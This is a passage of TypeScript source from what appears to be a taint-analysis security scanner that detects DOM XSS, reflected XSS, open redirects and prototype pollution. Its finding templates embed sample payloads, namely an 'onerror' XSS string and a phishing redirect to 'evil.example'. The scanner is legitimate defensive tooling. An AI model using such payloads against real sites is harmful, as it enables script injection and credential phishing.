                  title: 'DOM-Based XSS: Untrusted Input Flows into `dangerouslySetInnerHTML`',
                  description: `Untrusted data (${tainted.sourceLabel}) flows into React \`dangerouslySetInnerHTML\` without HTML sanitization.`,
                  vulnerabilityCategory: 'DOM-Based Cross-Site Scripting (XSS)',
                  cweId: 'CWE-79',
                  owaspCategory: 'A03:2021 Injection',
                  severity: 'High',
                  confidence: 'High',
                  verificationStatus: 'Strong Evidence',
                  verificationRationale: `Bounded inter-procedural taint trace confirmed flow from \`${tainted.sourceLabel}\` (${tainted.sourceFile}:${tainted.sourceLine}) into \`dangerouslySetInnerHTML\` without \`DOMPurify.sanitize()\`.`,
                  engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
                  file: curFile.path,
                  line,
                  column: col,
                  evidence: buildCodeEvidence(curFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
                  taintPath: makeFinalSteps(tainted, 'React dangerouslySetInnerHTML sink', curFile, line, nodeText(curCode, n)),
                  perspectives: getRulePerspectives('TAINT-DOM-XSS'),
                  userFriendlyExplanation:
                    `Untrusted data from \`${tainted.sourceLabel}\` is rendered as raw HTML inside \`dangerouslySetInnerHTML\`, bypassing React’s XSS escaping.`,
                  technicalExplanation:
                    'Tainted markup reaching `dangerouslySetInnerHTML` without DOMPurify sanitization executes arbitrary JavaScript in the origin.',
                  attackScenario: 'An attacker injects `<img src=x onerror=alert(document.domain)>` through the traced source.',
                  potentialImpact: 'Client-side XSS, session hijacking, and unauthorized user actions.',
                  recommendedRemediation: 'Render as normal JSX text `{value}` or sanitize with `DOMPurify.sanitize(value)`.',
                  verificationMethod: 'Verify XSS payloads in the traced source are escaped or sanitized.',
                  references: [{ standard: 'CWE', id: 'CWE-79', label: 'Cross-site Scripting (XSS)' }],
                  affectedComponents: ['React Component'],
                });
              }
            }
          }
        });
      };

      const processAssignment = (node: AstNode, curEnv: TaintEnv) => {
        const left = node.left as AstNode | undefined;
        const right = node.right as AstNode | undefined;
        if (!left || !right) return;
        const rightEval = evaluateExpr(right, curEnv);
        const line = nodeLine(node);
        const col = nodeCol(node);
        const snippet = nodeText(curCode, node).slice(0, 140);

        // 1. Check DOM sinks on left-hand side (`el.innerHTML = right`, `el.outerHTML = right`, `window.location.href = right`)
        if (isFrontendCtx && left.type === 'MemberExpression') {
          const prop = getMemberName(left);
          const objText = nodeText(curCode, left.object as AstNode);

          if (prop === 'innerHTML' || prop === 'outerHTML') {
            if (rightEval.provenHtmlSanitized || rightEval.value?.sanitizedFor.has('html')) {
              provenSanitizedDomSinks.add(`${curFile.path}:${line}`);
            }
          }
          if ((prop === 'innerHTML' || prop === 'outerHTML') && isUnsanitizedFor(rightEval.value, 'html')) {
            const tv = rightEval.value;
            emitOnce({
              ruleId: 'TAINT-DOM-XSS',
              vulnFamily: 'dom-xss',
              sinkKey: `dom-xss:${prop}:line:${line}`,
              title: `DOM-Based XSS: Untrusted Input Flows into \`${prop}\``,
              description: `Untrusted data (${tv.sourceLabel}) is assigned directly to DOM \`${prop}\` without HTML sanitization.`,
              vulnerabilityCategory: 'DOM-Based Cross-Site Scripting (XSS)',
              cweId: 'CWE-79',
              owaspCategory: 'A03:2021 Injection',
              severity: 'High',
              confidence: 'High',
              verificationStatus: 'Strong Evidence',
              verificationRationale: `Bounded inter-procedural taint trace confirmed untrusted source \`${tv.sourceLabel}\` (${tv.sourceFile}:${tv.sourceLine}) reaching \`${prop}\` without \`DOMPurify.sanitize()\`.`,
              engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
              file: curFile.path,
              line,
              column: col,
              evidence: buildCodeEvidence(curFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
              taintPath: makeFinalSteps(tv, `DOM HTML sink (${prop})`, curFile, line, snippet),
              perspectives: getRulePerspectives('TAINT-DOM-XSS'),
              userFriendlyExplanation:
                `Untrusted data from \`${tv.sourceLabel}\` is written into \`${prop}\`, which parses raw HTML and executes injected JavaScript in the user’s browser.`,
              technicalExplanation:
                `Tainted input flows into \`${prop}\` without passing through DOMPurify or equivalent HTML sanitization.`,
              attackScenario: 'An attacker supplies `<img src=x onerror=alert(document.domain)>` through URL parameters, postMessage, or API data.',
              potentialImpact: 'Client-side XSS, credential theft, and unauthorized browser actions.',
              recommendedRemediation: 'Use `element.textContent` for plain text, or sanitize HTML with `DOMPurify.sanitize()`.',
              verificationMethod: 'Supply `<img src=x onerror=alert(1)>` and confirm no script executes.',
              references: [{ standard: 'CWE', id: 'CWE-79', label: 'Cross-site Scripting (XSS)' }],
              affectedComponents: ['Browser DOM Sink'],
            });
          }

          if (((prop === 'href' && /(?:^|\.)location$/.test(objText)) || (prop === 'location' && /^(?:window|document|self|top)$/.test(objText))) && isUnsanitizedFor(rightEval.value, 'redirect')) {
            const tv = rightEval.value;
            emitOnce({
              ruleId: 'TAINT-OPEN-REDIRECT',
              vulnFamily: 'open-redirect',
              sinkKey: `redirect:location.href:line:${line}`,
              title: 'Client-Side Open Redirect via `window.location.href`',
              description: `Untrusted client-side value (${tv.sourceLabel}) directly controls browser redirection via \`${objText}.href\`.`,
              vulnerabilityCategory: 'Open Redirect',
              cweId: 'CWE-601',
              owaspCategory: 'A01:2021 Broken Access Control',
              severity: 'Medium',
              confidence: 'High',
              verificationStatus: 'Strong Evidence',
              verificationRationale: `Taint trace confirmed \`${tv.sourceLabel}\` flowing into \`${objText}.href\` without relative-path or origin allowlist validation.`,
              engine: 'Layer 3 — Bounded Inter-Procedural Taint Engine',
              file: curFile.path,
              line,
              column: col,
              evidence: buildCodeEvidence(curFile, line, 'Layer 3 — Bounded Inter-Procedural Taint Engine', { column: col }),
              taintPath: makeFinalSteps(tv, `Browser navigation sink (${objText}.href)`, curFile, line, snippet),
              perspectives: getRulePerspectives('TAINT-OPEN-REDIRECT'),
              userFriendlyExplanation:
                'Your frontend redirects users to an address taken from untrusted input without verifying it stays on your site.',
              technicalExplanation:
                'Unvalidated client-side redirects allow phishing redirects or `javascript:` URL execution.',
              attackScenario: 'An attacker distributes `?redirect=https://evil.example/login` to capture credentials.',
              potentialImpact: 'Phishing and credential theft.',
              recommendedRemediation: 'Verify redirect targets start with a single `/` and do not begin with `//`, or validate against an origin allowlist.',
              verificationMethod: 'Test `?redirect=https://example.org` and confirm it is rejected.',
              references: [{ standard: 'CWE', id: 'CWE-601', label: 'URL Redirection to Untrusted Site' }],
              affectedComponents: ['Client Navigation'],
            });
          }
        }

        // Koa serves a string that starts with `<` as HTML.
        if (isBackendCtx && left.type === 'MemberExpression' && /^ctx\.(?:response\.)?body$/.test(nodeText(curCode, left)) && isUnsanitizedFor(rightEval.value, 'html')
          && right.type !== 'ObjectExpression' && right.type !== 'ArrayExpression' && !/^req\.body$/.test(rightEval.value.sourceLabel)
          && !/ctx\.(?:response\.)?type\s*=\s*['"](?!html|text\/html)/.test(curCode) && !/(?:^|[\\/])(?:tests?|__tests__|bench)[\\/]|\.(?:test|spec)\./.test(curFile.path)) {
          emitFinding('TAINT-REFLECTED-XSS', 'reflected-xss', 'CWE-79', 'High', 'Server-Side Reflected XSS via `ctx.body`', 'Escape the value for HTML, set a non-HTML content type, or answer with an object.', rightEval.value, curFile, line, col, snippet);
        }

        // 2. Propagate or clear variable taint on AssignmentExpression (`x = expr`, `x += expr`, `obj.prop = expr`)
        if (left.type === 'Identifier' && typeof left.name === 'string') {
          const varName = left.name;
          if (node.operator === '+=') {
            if (rightEval.value) {
              const appended = combineTaint([curEnv.vars.get(varName), rightEval.value])!;
              // The start of the text, and with it the host or the SQL verb, was fixed where the variable began.
              const start = new RegExp(`\\b${varName}\\s*=\\s*(['"\`][\\s\\S]{0,400})`).exec(curCode)?.[1] ?? '';
              if (SQL_TEXT.test(start)) appended.inSql = true;
              seal(appended, !curEnv.vars.has(varName) && /^.[a-z]+:\/\/[^/?#'"`$]+[/?#]/i.test(start) ? ['nosql', 'redirect', 'ssrf'] : ['nosql']);
              curEnv.vars.set(
                varName,
                appendStep(appended, {
                  role: 'propagator',
                  label: `Appended to variable "${varName}"`,
                  file: curFile.path,
                  line,
                  snippet,
                }),
              );
            }
          } else {
            // Simple reassignment `x = expr`: overwrites previous taint (clears if clean!)
            if (rightEval.value) {
              curEnv.vars.set(
                varName,
                appendStep(rightEval.value, {
                  role: 'propagator',
                  label: `Assigned to variable "${varName}"`,
                  file: curFile.path,
                  line,
                  snippet,
                }),
              );
            } else {
              curEnv.vars.delete(varName);
            }
            if (rightEval.props && rightEval.props.size > 0) {
              curEnv.props.set(varName, rightEval.props);
            } else {
              curEnv.props.delete(varName);
            }
            if (rightEval.provenHtmlSanitized || rightEval.value?.sanitizedFor.has('html')) {
              curEnv.provenHtmlSanitizedVars.add(varName);
            } else {
              curEnv.provenHtmlSanitizedVars.delete(varName);
            }
          }
        } else if (left.type === 'MemberExpression') {
          const obj = left.object as AstNode | undefined;
          const propName = getMemberName(left);
          // `store[a][b] = c` with `a` and `b` from the request writes into Object.prototype when `a` is "__proto__".
          if (left.computed && obj?.type === 'MemberExpression' && obj.computed && !/__proto__|hasOwn|Object\.create\(null\)|new Map\b/.test(nodeText(curCode, bodyNode))) {
            const outer = evaluateExpr(obj.property as AstNode, curEnv).value;
            const inner = evaluateExpr(left.property as AstNode, curEnv).value;
            if (outer && inner) emitPollution(outer, curFile, line, col, snippet, `${nodeText(curCode, left)} =`);
          }
          const owner = obj?.type === 'ThisExpression' ? 'this' : obj?.type === 'Identifier' ? String(obj.name) : '';
          if (owner && propName) {
            let pMap = curEnv.props.get(owner);
            if (!pMap) {
              pMap = new Map();
              curEnv.props.set(owner, pMap);
            }
            const held = wholeOf(rightEval);
            if (held) {
              pMap.set(
                propName,
                appendStep(held, {
                  role: 'propagator',
                  label: `Assigned to property "${owner}.${propName}"`,
                  file: curFile.path,
                  line,
                  snippet,
                }),
              );
            } else if (node.operator === '=') {
              pMap.delete(propName);
            }
          } else if (owner && left.computed) {
            // `fields[key] = value`: a key from the request makes the names of the object input too, a value only its contents.
            const key = evaluateExpr(left.property as AstNode, curEnv).value;
            const held = wholeOf(rightEval);
            if (key && isUnsanitizedFor(key, 'sql')) curEnv.vars.set(owner, combineTaint([curEnv.vars.get(owner) ?? null, key, held])!);
            else if (key || held) curEnv.props.set(owner, new Map([...(curEnv.props.get(owner) ?? []), ['*', cloneTaint((held ?? key)!)]]));
          }
        }
      };

      const bindPattern = (
        pattern: AstNode | undefined,
        evalRes: EvalResult,
        curEnv: TaintEnv,
        line: number,
        snippet: string,
      ) => {
        if (!pattern) return;
        if (pattern.type === 'Identifier' && typeof pattern.name === 'string') {
          if (evalRes.value) {
            curEnv.vars.set(
              pattern.name,
              appendStep(evalRes.value, {
                role: 'propagator',
                label: `Assigned to "${pattern.name}"`,
                file: curFile.path,
                line,
                snippet,
              }),
            );
          } else {
            curEnv.vars.delete(pattern.name);
          }
          if (evalRes.props && evalRes.props.size > 0) {
            curEnv.props.set(pattern.name, evalRes.props);
          } else {
            curEnv.props.delete(pattern.name);
          }
          if (evalRes.provenHtmlSanitized || evalRes.value?.sanitizedFor.has('html')) {
            curEnv.provenHtmlSanitizedVars.add(pattern.name);
          } else {
            curEnv.provenHtmlSanitizedVars.delete(pattern.name);
          }
        } else if (pattern.type === 'ObjectPattern') {
          for (const p of (pattern.properties as AstNode[] | undefined) || []) {
            if (p.type === 'RestElement') {
              const arg = p.argument as AstNode | undefined;
              if (arg?.type === 'Identifier' && typeof arg.name === 'string') {
                if (evalRes.value) {
                  const rest = cloneTaint(evalRes.value);
                  const removed = ((pattern.properties as AstNode[]) || []).map((x) => String((x.key as AstNode | undefined)?.name ?? ''));
                  if (removed.some((k) => SENSITIVE_KEY.test(k))) rest.sanitizedFor.add('log');
                  curEnv.vars.set(arg.name, rest);
                }
                if (evalRes.props) curEnv.props.set(arg.name, evalRes.props);
              }
            } else if (p.type === 'ObjectProperty') {
              const keyName = String((p.key as AstNode | undefined)?.name || getStringValue(p.key as AstNode) || '');
              const valNode = p.value as AstNode | undefined;
              const targetPattern =
                valNode?.type === 'AssignmentPattern' ? (valNode.left as AstNode) : valNode;
              if (!keyName || !targetPattern) continue;

              // Field-sensitive destructuring: if source is an object with tracked properties, ONLY taint matching keys!
              if (evalRes.value && !holdsField(evalRes.value, keyName)) {
                bindPattern(targetPattern, { value: null }, curEnv, line, snippet);
              } else if (evalRes.props && !evalRes.value) {
                if (evalRes.props.has(keyName)) {
                  bindPattern(targetPattern, { value: cloneTaint(evalRes.props.get(keyName)!) }, curEnv, line, snippet);
                } else {
                  bindPattern(targetPattern, { value: null }, curEnv, line, snippet);
                }
              } else if (evalRes.value) {
                bindPattern(
                  targetPattern,
                  {
                    value: appendStep(flatQuery && evalRes.value.sourceLabel === 'req.query' ? seal(cloneTaint(evalRes.value), ['nosql']) : fieldOf(evalRes.value, keyName), {
                      role: 'propagator',
                      label: `Destructured property "${keyName}"`,
                      file: curFile.path,
                      line,
                      snippet,
                    }),
                  },
                  curEnv,
                  line,
                  snippet,
                );
              }
            }
          }
        } else if (pattern.type === 'ArrayPattern') {
          for (const el of (pattern.elements as (AstNode | null)[] | undefined) || []) {
            if (!el) continue;
            bindPattern(el, evalRes, curEnv, line, snippet);
          }
        }
      };

      const processStatements = (stmts: AstNode[], curEnv: TaintEnv) => {
        for (const stmt of stmts) {
          if (!stmt || typeof stmt !== 'object') continue;

          if (stmt.type === 'VariableDeclaration') {
            for (const decl of (stmt.declarations as AstNode[] | undefined) || []) {
              const id = decl.id as AstNode | undefined;
              const init = decl.init as AstNode | undefined;
              if (!init) continue;

              // Track `const rel = path.relative(baseDir, resolvedPath)` for Task G boundary checks
              const initCallee = init.callee as AstNode | undefined;
              if (
                id?.type === 'Identifier' &&
                typeof id.name === 'string' &&
                init.type === 'CallExpression' &&
                (getMemberName(initCallee) === 'relative' || initCallee?.name === 'relative') &&
                Array.isArray(init.arguments) &&
                init.arguments.length >= 2 &&
                (init.arguments[1] as AstNode).type === 'Identifier'
              ) {
                curEnv.relativePathOf.set(id.name, String((init.arguments[1] as AstNode).name));
              }

              // `const u = new URL(x)`: a later check of `u.hostname` is a check of `x`.
              if (id?.type === 'Identifier' && init.type === 'NewExpression' && nodeText(curCode, init.callee as AstNode) === 'URL') {
                const from = checkedName(curCode, (init.arguments as AstNode[])[0]);
                if (from) curEnv.relativePathOf.set(String(id.name), from);
              }

              // `const { action } = ...; const run = handlers[action]` is called later as `run(x)`.
              if (id?.type === 'Identifier' && init.type === 'MemberExpression' && init.computed && getMemberName(init) === null && (init.object as AstNode).type === 'Identifier' &&
                tableFunctions(currentMod, String((init.object as AstNode).name)).length > 0) {
                curEnv.localFns.set(String(id.name), init);
              }

              // What a later `if (!result)` will mean for the checked input
              const call = unwrapTsExpr((init.type === 'AwaitExpression' ? init.argument : init) as AstNode);
              if (call?.type === 'CallExpression' && id) {
                const method = getMemberName(call.callee as AstNode);
                const source = unwrapTsExpr((call.callee as AstNode).object as AstNode | undefined);
                const [regex, subject] = method === 'exec' ? [source, (call.arguments as AstNode[])[0]] : method === 'match' ? [unwrapTsExpr((call.arguments as AstNode[])[0]), source] : [];
                const pattern = regex?.type === 'RegExpLiteral' ? String(regex.pattern) : regex?.type === 'Identifier' ? curEnv.localRegexes.get(String(regex.name)) ?? getModRegexes(currentMod).get(String(regex.name)) : undefined;
                const matchedName = pattern && isClosedPattern(pattern) ? checkedName(curCode, subject as AstNode) : null;
                const names = matchedName ? [matchedName] : validatedNames(curCode, call);
                const holders = id.type === 'Identifier' ? [id] : id.type === 'ObjectPattern' ? ((id.properties as AstNode[]) ?? []).map((p) => p.value as AstNode | undefined) : [];
                if (names.length > 0) for (const h of holders) if (h?.type === 'Identifier') (curEnv.outcomes ??= new Map()).set(String(h.name), { names, closed: Boolean(matchedName) });
              }

              // Track local child_process aliases/promisify wrappers and regex literals
              recordLocalChildProcessAlias(id, init, curCode, getModCpBindings(currentMod), curEnv.localCpAliases);
              if (id?.type === 'Identifier' && typeof id.name === 'string') {
                const unwrappedInit = unwrapTsExpr(init);
                if (unwrappedInit?.type === 'RegExpLiteral' && typeof unwrappedInit.pattern === 'string') {
                  curEnv.localRegexes.set(id.name, unwrappedInit.pattern);
                }
              }

              // Track local closure arrow/function expressions (`const searchCriteria = () => ...`)
              if (
                id?.type === 'Identifier' &&
                typeof id.name === 'string' &&
                (init.type === 'ArrowFunctionExpression' || init.type === 'FunctionExpression') &&
                init.body
              ) {
                curEnv.localFns.set(id.name, init);
                continue;
              }

              // `const { body: { name } } = req`
              const evalRes: EvalResult = isBackendCtx && id?.type === 'ObjectPattern' && isRequestName(nodeText(curCode, init), curEnv)
                ? { value: null, props: new Map(['body', 'query', 'params', 'headers', 'cookies'].map((k) => [k, makeSourceTaint(`req.${k}`, curFile, nodeLine(decl), nodeText(curCode, decl))])) }
                : evaluateExpr(init, curEnv);
              bindPattern(id, evalRes, curEnv, nodeLine(decl), nodeText(curCode, decl).slice(0, 140));
            }
          } else if (stmt.type === 'ExpressionStatement') {
            const expr = stmt.expression as AstNode | undefined;
            if (expr?.type === 'AssignmentExpression') {
              processAssignment(expr, curEnv);
            } else if (expr) {
              evaluateExpr(expr, curEnv);
            }
          } else if (stmt.type === 'IfStatement') {
            const test = stmt.test as AstNode | undefined;
            const consequent = stmt.consequent as AstNode | undefined;
            const alternate = stmt.alternate as AstNode | undefined;
            const staticCond = evalStaticBooleanCondition(test);

            // Dead/unreachable branch elimination: never propagate taint from `if (false)` or dead else branches!
            if (staticCond === true) {
              if (consequent) {
                processStatements(
                  consequent.type === 'BlockStatement'
                    ? ((consequent.body as AstNode[] | undefined) || [])
                    : [consequent],
                  curEnv,
                );
              }
              continue;
            }
            if (staticCond === false) {
              if (alternate) {
                processStatements(
                  alternate.type === 'BlockStatement'
                    ? ((alternate.body as AstNode[] | undefined) || [])
                    : [alternate],
                  curEnv,
                );
              }
              continue;
            }

            const condText = test ? nodeText(curCode, test).slice(0, 70) : 'cond';
            evaluateExpr(test, curEnv);
            const guards = extractGuardFromCondition(curCode, test, curEnv, getModRegexes(currentMod), getModLists(currentMod));
            const preKeys = new Set(curEnv.vars.keys());

            const consEnv = cloneEnv(curEnv);
            const altEnv = cloneEnv(curEnv);

            for (const g of guards) {
              if (!g.negated) {
                applyGuardToEnv(consEnv, g);
              } else {
                applyGuardToEnv(altEnv, g);
              }
            }

            if (consequent) {
              processStatements(
                consequent.type === 'BlockStatement'
                  ? ((consequent.body as AstNode[] | undefined) || [])
                  : [consequent],
                consEnv,
              );
              for (const [k, tv] of consEnv.vars.entries()) {
                if (!preKeys.has(k) || tv.steps.length !== curEnv.vars.get(k)?.steps.length) {
                  consEnv.vars.set(k, addBranchCondition(tv, `if (${condText})`));
                }
              }
            }
            const consExits = stmtAlwaysExits(consequent);
            const passes = test?.type === 'CallExpression' && /valid/i.test(nodeText(curCode, test.callee as AstNode)) && !/errors|invalid/i.test(nodeText(curCode, test.callee as AstNode));
            const checkedByTest = !consExits || !test || passes ? [] : validatedNames(curCode, test);
            if (consExits && test) walkAst(test, (n) => {
              const outcome = n.type === 'Identifier' ? curEnv.outcomes?.get(String(n.name)) : undefined;
              if (outcome && !outcome.closed) checkedByTest.push(...outcome.names);
            });
            if (checkedByTest.some((n) => isRequestName(n, curEnv))) checkedByTest.push(...(coercedFields(curCode).length > 0 ? coercedFields(curCode) : ['req.body', 'req.query']));
            if (checkedByTest.length > 0) applyValidation(altEnv, checkedByTest);
            if (alternate) {
              processStatements(
                alternate.type === 'BlockStatement'
                  ? ((alternate.body as AstNode[] | undefined) || [])
                  : [alternate],
                altEnv,
              );
              for (const [k, tv] of altEnv.vars.entries()) {
                if (!preKeys.has(k) || tv.steps.length !== curEnv.vars.get(k)?.steps.length) {
                  altEnv.vars.set(k, addBranchCondition(tv, `else (!(${condText}))`));
                }
              }
            }

            const altExits = alternate ? stmtAlwaysExits(alternate) : false;

            // Control-flow join across non-exiting branches (preserves branch reassignments AND early-return guards!)
            if (consExits && !altExits) {
              mergeBranchEnvs(curEnv, [altEnv]);
            } else if (!consExits && altExits) {
              mergeBranchEnvs(curEnv, [consEnv]);
            } else if (!consExits && !altExits) {
              mergeBranchEnvs(curEnv, [consEnv, altEnv]);
            }
          } else if (stmt.type === 'BlockStatement') {
            processStatements((stmt.body as AstNode[] | undefined) || [], curEnv);
          } else if (stmt.type === 'TryStatement') {
            const preTryEnv = cloneEnv(curEnv);
            const tryEnv = cloneEnv(curEnv);
            if (stmt.block) {
              processStatements(((stmt.block as AstNode).body as AstNode[] | undefined) || [], tryEnv);
            }
            const handler = stmt.handler as AstNode | undefined;
            const tryExits = stmtAlwaysExits(stmt.block as AstNode | undefined);
            const nonExitingTryBranches: TaintEnv[] = tryExits ? [] : [tryEnv];
            if (handler?.body) {
              const catchEnv = cloneEnv(preTryEnv);
              mergeBranchEnvs(catchEnv, [preTryEnv, tryEnv]);
              processStatements(((handler.body as AstNode).body as AstNode[] | undefined) || [], catchEnv);
              if (!stmtAlwaysExits(handler.body as AstNode | undefined)) {
                nonExitingTryBranches.push(catchEnv);
              }
            }
            if (nonExitingTryBranches.length > 0) {
              mergeBranchEnvs(curEnv, nonExitingTryBranches);
            }
            if (stmt.finalizer) {
              processStatements(((stmt.finalizer as AstNode).body as AstNode[] | undefined) || [], curEnv);
            }
          } else if (
            stmt.type === 'ForStatement' ||
            stmt.type === 'ForOfStatement' ||
            stmt.type === 'ForInStatement' ||
            stmt.type === 'WhileStatement' ||
            stmt.type === 'DoWhileStatement'
          ) {
            const init = stmt.init as AstNode | undefined;
            if (init) processStatements([init.type === 'VariableDeclaration' ? init : { type: 'ExpressionStatement', expression: init }], curEnv);
            if (stmt.test) evaluateExpr(stmt.test as AstNode, curEnv);
            const loopBody = stmt.body as AstNode | undefined;
            if ((stmt.type === 'ForOfStatement' || stmt.type === 'ForInStatement') && stmt.right) {
              // `for await (const chunk of req)` reads the raw request body.
              const isBody = isBackendCtx && stmt.await && isRequestName(nodeText(curCode, stmt.right as AstNode), curEnv);
              const each = isBody ? seal(makeSourceTaint('req.body', curFile, nodeLine(stmt), nodeText(curCode, stmt.right as AstNode)), ['nosql']) : wholeOf(evaluateExpr(stmt.right as AstNode, curEnv));
              const left = stmt.left as AstNode;
              const target = left.type === 'VariableDeclaration' ? ((left.declarations as AstNode[])[0]?.id as AstNode) : left;
              if (each) bindPattern(target, { value: each }, curEnv, nodeLine(stmt), nodeText(curCode, stmt).slice(0, 120));
            }
            if (loopBody) {
              processStatements(
                loopBody.type === 'BlockStatement' ? ((loopBody.body as AstNode[] | undefined) || []) : [loopBody],
                curEnv,
              );
            }
          } else if (stmt.type === 'ThrowStatement') {
            evaluateExpr(stmt.argument as AstNode, curEnv);
          } else if (stmt.type === 'LabeledStatement') {
            processStatements([stmt.body as AstNode], curEnv);
          } else if (stmt.type === 'ReturnStatement') {
            const arg = stmt.argument as AstNode | undefined;
            if (arg) {
              const retEval = evaluateExpr(arg, curEnv);
              const target = curEnv.redirects ? retEval.props?.get('url') : undefined;
              if (target && isUnsanitizedFor(target, 'redirect')) emitFinding('TAINT-OPEN-REDIRECT', 'open-redirect', 'CWE-601', 'Medium', 'Server-Side Open Redirect via @Redirect()', 'Allow only relative paths or an explicit host allow-list.', target, curFile, nodeLine(stmt), nodeCol(stmt), nodeText(curCode, stmt));
              const isSafeHtmlRet = Boolean(
                retEval.provenHtmlSanitized || retEval.value?.sanitizedFor.has('html'),
              );
              if (!isSafeHtmlRet && !isConstantLiteralNode(arg)) {
                sawUnsanitizedReturn = true;
              }
              if (retEval.value || (retEval.props && retEval.props.size > 0)) {
                returnResult = {
                  value: retEval.value && returnResult.value
                    ? joinTaintValues(returnResult.value, retEval.value)
                    : retEval.value || returnResult.value,
                  props: retEval.props || returnResult.props,
                  provenHtmlSanitized: !sawUnsanitizedReturn && isSafeHtmlRet ? true : undefined,
                };
              } else if (isSafeHtmlRet && !sawUnsanitizedReturn && !returnResult.value) {
                returnResult = { value: null, provenHtmlSanitized: true };
              }
              checkJsxSinksInNode(arg, curEnv);
            }
          } else if (stmt.type === 'SwitchStatement') {
            const cases = (stmt.cases as AstNode[] | undefined) || [];
            const caseEnvs: TaintEnv[] = [];
            let hasDefault = false;
            let fallthroughEnv: TaintEnv | null = null;
            const discrText = stmt.discriminant ? nodeText(curCode, stmt.discriminant as AstNode).slice(0, 40) : 'switch';

            const stmtsBreak = (cStmts: AstNode[]): boolean =>
              cStmts.some((s) => s.type === 'BreakStatement');
            const stmtsExit = (cStmts: AstNode[]): boolean =>
              cStmts.some((s) => stmtAlwaysExits(s));

            for (let idx = 0; idx < cases.length; idx++) {
              const c = cases[idx];
              if (!c.test) hasDefault = true;
              const caseLabel = c.test
                ? `switch (${discrText}) case ${nodeText(curCode, c.test as AstNode).slice(0, 30)}`
                : `switch (${discrText}) default`;

              // A case can be entered fresh from `curEnv` OR via fallthrough from the preceding case
              const cEnv = cloneEnv(curEnv);
              if (fallthroughEnv) {
                mergeBranchEnvs(cEnv, [cloneEnv(curEnv), fallthroughEnv]);
              }
              const preCaseKeys = new Set(cEnv.vars.keys());
              const cStmts = (c.consequent as AstNode[] | undefined) || [];
              processStatements(cStmts, cEnv);

              for (const [k, tv] of cEnv.vars.entries()) {
                if (!preCaseKeys.has(k) || tv.steps.length !== curEnv.vars.get(k)?.steps.length) {
                  cEnv.vars.set(k, addBranchCondition(tv, caseLabel));
                }
              }

              if (stmtsExit(cStmts)) {
                fallthroughEnv = null;
              } else if (stmtsBreak(cStmts) || idx === cases.length - 1) {
                caseEnvs.push(cEnv);
                fallthroughEnv = null;
              } else {
                // No break/return/throw -> fall through into the next case clause!
                fallthroughEnv = cEnv;
              }
            }
            if (!hasDefault) {
              caseEnvs.push(cloneEnv(curEnv));
            }
            if (caseEnvs.length > 0) {
              mergeBranchEnvs(curEnv, caseEnvs);
            }
          }

          // Also scan inline JSX expressions in statements (e.g. `const el = <div dangerouslySetInnerHTML={{ __html: x }} />`)
          if (isFrontendCtx && stmt.type !== 'ReturnStatement') {
            checkJsxSinksInNode(stmt, curEnv);
          }
        }
      };

      if (bodyNode.type === 'BlockStatement') {
        processStatements((bodyNode.body as AstNode[] | undefined) || [], env);
      } else {
        // Expression-bodied arrow function: `const f = (x) => x.trim()`
        const ev = evaluateExpr(bodyNode, env);
        if (ev.value || (ev.props && ev.props.size > 0) || ev.provenHtmlSanitized) {
          returnResult = ev;
        }
        checkJsxSinksInNode(bodyNode, env);
      }

      if (sawUnsanitizedReturn) {
        returnResult.provenHtmlSanitized = undefined;
      }

      return returnResult;
    };

    // Build quick reverse map from method AST node -> ownerObject name so `this.method(...)` resolves cleanly
    const ownerByMethodNode = new Map<AstNode, string>();
    for (const [ownerName, methodMap] of mod.methodsByOwner.entries()) {
      for (const fn of methodMap.values()) {
        ownerByMethodNode.set(fn.node, ownerName);
      }
    }

    // Analyze every route handler, event listener, React component, and top-level function in this module
    walkAst(mod.ast, (node) => {
      if (isBudgetExhausted(budget)) return;
      if (
        node.type === 'FunctionDeclaration' ||
        node.type === 'FunctionExpression' ||
        node.type === 'ArrowFunctionExpression' ||
        node.type === 'ObjectMethod' ||
        node.type === 'ClassMethod'
      ) {
        const body = node.body as AstNode | undefined;
        if (!body) return;

        // Seed destructured Express Request parameters: `({ params, query, body }: Request, res: Response) => ...`
        const scopeEnv = createEmptyEnv();
        if (allowBackend) {
          const fnParams = (node.params as AstNode[] | undefined) || [];
          const firstParam = fnParams[0];
          const secondParam = fnParams[1];
          const secondParamName =
            secondParam?.type === 'Identifier' ? String(secondParam.name) : '';
          const firstParamText = firstParam ? nodeText(file.content, firstParam) : '';
          const looksLikeExpressHandler =
            firstParam?.type === 'ObjectPattern' &&
            (/^(?:res|response|reply)$/i.test(secondParamName) || /:\s*Request\b/.test(firstParamText));

          if (looksLikeExpressHandler) {
            const untrustedReqKeys = new Set(['body', 'query', 'params', 'headers', 'cookies']);
            for (const prop of (firstParam.properties as AstNode[] | undefined) || []) {
              if (prop.type !== 'ObjectProperty') continue;
              const keyName = String(
                (prop.key as AstNode | undefined)?.name || getStringValue(prop.key as AstNode) || '',
              );
              if (!untrustedReqKeys.has(keyName)) continue;
              const valNode = prop.value as AstNode | undefined;
              const target =
                valNode?.type === 'AssignmentPattern' ? (valNode.left as AstNode) : valNode;
              if (target?.type === 'Identifier' && typeof target.name === 'string') {
                scopeEnv.vars.set(
                  target.name,
                  makeSourceTaint(
                    `req.${keyName}`,
                    file,
                    nodeLine(prop),
                    firstParamText.slice(0, 120),
                  ),
                );
              }
            }
          }
        }

        const entry = entries.get(node);
        if (entry?.request) scopeEnv.requestAliases.add(entry.request);
        if (entry) {
          for (const seed of entry.seeds) {
            const value = makeSourceTaint(seed.label, file, seed.line, `${seed.label} → ${seed.name}`);
            if (seed.label === MODEL_TOOL) {
              const schema = schemas.shape(file.path, file.content, seed.schema!);
              if (seed.key ? !schema.fields.has(seed.key) : schema.fields.size === 0) continue;
              value.fields = seed.key ? undefined : schema.fields;
              // Fetching pages and reading files is what many tools are for; writing SQL or shell text is not.
              seal(value, ALL_CONTEXTS.filter((c) => c !== 'sql' && c !== 'cmd'));
            }
            scopeEnv.vars.set(seed.name, seed.typed ? seal(value, ['nosql']) : value);
          }
          if (entry.seeds.length > 0) scopeEnv.unowned = entry.unowned;
          scopeEnv.redirects = entry.redirects;
        }
        scopeEnv.params = new Set(((node.params as AstNode[] | undefined) || []).filter((p) => p.type === 'Identifier').map((p) => String(p.name)));

        const fnId = (node.id as AstNode | undefined)?.name
          ? `${file.path}::${String((node.id as AstNode).name)}`
          : `${file.path}::anon@${nodeLine(node)}`;
        const enclosingOwner = ownerByMethodNode.get(node);

